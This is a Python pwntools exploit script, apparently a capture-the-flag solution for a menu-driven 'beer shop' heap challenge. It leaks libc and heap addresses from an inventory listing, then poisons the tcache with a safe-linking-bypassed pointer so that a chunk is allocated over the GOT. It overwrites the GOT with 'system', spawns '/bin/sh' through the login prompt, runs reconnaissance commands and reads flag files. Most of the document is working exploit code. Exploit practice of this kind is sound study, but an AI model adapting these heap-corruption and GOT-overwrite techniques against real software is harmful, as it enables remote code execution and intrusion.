import sys; sys.argv=['x']+sys.argv[1:]
from lib import *
from pwn import p64
GOT_OFF=[0xade30,0x89dc0,0x19b980,0x87cc0,0x19bc40,0x138120,0x60100,0x1a82f0,
         0x11bd20,0xae8a0,0x19b420,0x8f1e0,0x198c40,0xad750,0xae1a0,0x88630,0x5fe10,0x47ba0]
SYSTEM=0x58750; GOT=0x406000
OFF_tF=0x1ef0  # measured deterministically across repeated local runs w/ identical op sequence
def pr(*a): print(*a); sys.stdout.flush()
def buy(p,i): p.recvuntil(b">"); p.sendline(b"1"); p.recvuntil(b">"); p.sendline(str(i).encode())
def inv_lines(p): p.recvuntil(b">"); p.sendline(b"3"); return p.recvuntil(b"1. Buy beer",timeout=5).split(b"\n")

p=start()
login(p,b"admin",b"p4ssw0rd")
for i in range(8): acreate(p,("A%d"%i).encode()*3,5)
alogout(p); register(p,b"bob",b"cc"); login(p,b"bob",b"cc")
for i in range(8): buy(p,11+i)
for i in range(8): drink(p,1)
ulogout(p); login(p,b"admin",b"p4ssw0rd")
for i in range(7): acreate(p,("D%d"%i).encode()*3,5)
acreate(p,b"",0); alogout(p); login(p,b"admin",b"p4ssw0rd"); acreate(p,b"",0)
alogout(p); login(p,b"bob",b"cc"); buy(p,18); buy(p,19)
lines=inv_lines(p); l1=lines[1][3:]; l2=lines[2][3:]
libc=int.from_bytes(l1.ljust(8,b'\0'),'little')-0x204c30
heap=(int.from_bytes(l2.ljust(8,b'\0'),'little')<<12)-0x1000
pr("libc=%#x heap=%#x"%(libc,heap))
assert 0x700000000000<libc<0x800000000000 and heap&0xfff==0, "leak sanity failed"
ulogout(p); login(p,b"admin",b"p4ssw0rd")
for i in range(20): acreate(p,("X%02d"%i).encode()*2,5)
acreate(p,b"TTTR"*2,5); acreate(p,b"TTTF"*2,5)
alogout(p); login(p,b"bob",b"cc")
buy(p,40); buy(p,41)
drink(p,4); drink(p,3)
ulogout(p); login(p,b"admin",b"p4ssw0rd")
F=heap+OFF_tF; Ffd=GOT ^ (F>>12)
acreate(p, b"A"*136 + p64(0x91) + p64(Ffd), 5)
acreate(p,b"DUMMY",5)
got=b"".join(p64((libc+o) if i else (libc+SYSTEM)) for i,o in enumerate(GOT_OFF))
acreate(p,got,5)
pr("GOT rewritten, system=%#x"%(libc+SYSTEM))
alogout(p)
p.recvuntil(b">"); p.sendline(b"1")
p.recvuntil(b"Username"); p.sendline(b"/bin/sh\x00")
p.recvuntil(b"Password"); p.sendline(b"x")
time.sleep(1.0)
pr("AFTER PASSWORD:", p.recv(timeout=2))
p.sendline(b"echo WINWINWIN_WORKS")
time.sleep(1.0)
d=p.recv(timeout=3); pr("SHELL:",d)
if b"WINWINWIN_WORKS" in d:
    pr("=== SHELL CONFIRMED ===")
    p.sendline(b"id; pwd; ls -la /")
    time.sleep(1.0); pr("ENV:",p.recv(timeout=3))
    p.sendline(b"find / -maxdepth 4 -iname 'flag*' 2>/dev/null")
    time.sleep(1.0); pr("FIND:",p.recv(timeout=3))
    p.sendline(b"cat flag.txt 2>/dev/null; cat /flag.txt 2>/dev/null; cat /app/flag.txt 2>/dev/null")
    time.sleep(1.0); pr("FLAG:",p.recv(timeout=3))
p.close()
